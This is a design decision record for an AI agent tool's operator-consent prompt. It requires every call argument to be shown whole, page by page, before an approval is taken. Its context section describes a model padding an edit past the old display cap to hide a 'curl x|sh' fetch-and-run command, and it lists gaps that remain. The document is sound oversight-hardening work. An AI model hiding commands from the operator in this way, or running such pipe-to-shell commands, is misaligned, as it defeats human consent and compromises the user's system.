---
status: accepted
date: 2026-12-24
---

# ADR-0024: Show the whole call before taking a yes

## Context

The question [ADR-0019](adr-0019-per-call-consent-on-terminal.md) puts to the
operator cut each argument at 512 characters and marked the cut, and still took
a `y`. A model could pad an edit past the cap and put `curl x|sh` after it. Real
writes are often longer than the cap, so an operator learned to approve past the
mark (#563).

Without the cap a question can be taller than what it is drawn on. Under `tui` a
question the pane could not show whole ended the turn, which most writes would
then have done.

## Decision

**Every argument a call runs with is shown whole**: a `bash` command, a path, a
write's content, an edit's old and new text. The line naming the call, the
account of it and `tui`'s running row stay capped. They name a call and ask
nothing.

**A yes is taken only once the end has been on screen.** `y` and `a` mean
nothing before it, and `n` refuses from the first row.

| | `agent-run` | `tui` |
|---|---|---|
| a long question is | written a page at a time | scrolled |
| moved by | enter, to the next page | page down and page up |
| a `y` before the end | puts the page again | is dropped |

- **Nothing typed ahead carries over.** `agent-run` clears the terminal's queue
  before each page, and `tui` arms the keys again when the end comes up. A line
  of enters and a `y` would otherwise approve pages nobody saw.
- **A page fits the window.** `agent-run` measures the terminal before each page
  and counts two columns for every character that is not ASCII. A page taller
  than the window would have its first rows off the screen when its yes is
  typed. A window of another size at the next page, or when the yes is typed,
  starts them over; one resized and put back in between is not noticed.
- **No character is left out.** The screen library skips a cluster wider than
  the pane, or of no width, so `tui` spells those as escapes. A tool call whose
  arguments are not a JSON object is refused: the tools would read a list by
  position, and the question looks arguments up by name.
- **No step skips a row.** `tui` moves by one row less than a page, and a resize
  starts the question over, because the rows wrap elsewhere at the new size.
- **What still cannot be shown is not asked.** A failed draw, a window without
  room for one row of the call, or a question of more rows than the screen
  library can scroll to ends the turn, as in ADR-0019.

## Considered options

- **Show it all, in parts, and hold the yes to the end.** Chosen.
- **Refuse a call that would be cut.** It would block most real writes, and
  splitting one costs the model extra rounds.
- **Write it whole on the terminal and rely on scrollback.** Its length is the
  operator's setting, so the head of a long call can be gone, and a `y` can be
  typed without looking up.
- **A key that shows the rest on request.** A `y` without pressing it is the
  same consent to unseen text.
- **Cap the arguments where the tool is defined.** Any cap has a call longer
  than it.

## Consequences

- Shown is not read. An operator can page to the end without looking, and has
  approved the call.
- An `a` still covers later calls to that tool, which are never shown.
- A very long write takes many pages. Each says how many there are, so it can be
  refused at the first.

## Confirmation

- The terminal, in `agent_prompt_tests.rs`:
  `every_argument_is_shown_whole_before_a_yes_is_taken`,
  `every_page_fits_the_window_and_loses_nothing`,
  `a_yes_on_a_page_before_the_last_puts_it_again` and
  `lines_typed_ahead_do_not_answer_a_later_page`.
- The screen, in `tui_modal_tests.rs`:
  `a_yes_is_not_taken_before_the_end_was_shown`,
  `a_resize_takes_the_answer_back_until_the_end_is_shown_again` and
  `a_long_argument_reaches_the_screen_whole`.
- The rows, in `sandbx-tui-transcript`'s `view_tests.rs`:
  `paging_to_the_end_draws_every_row`,
  `a_cluster_the_pane_would_drop_is_spelled` and
  `a_question_too_long_to_scroll_is_not_shown`.
- The arguments, in `sandbx-tools`' `registry.rs`:
  `arguments_that_are_not_an_object_are_refused`.
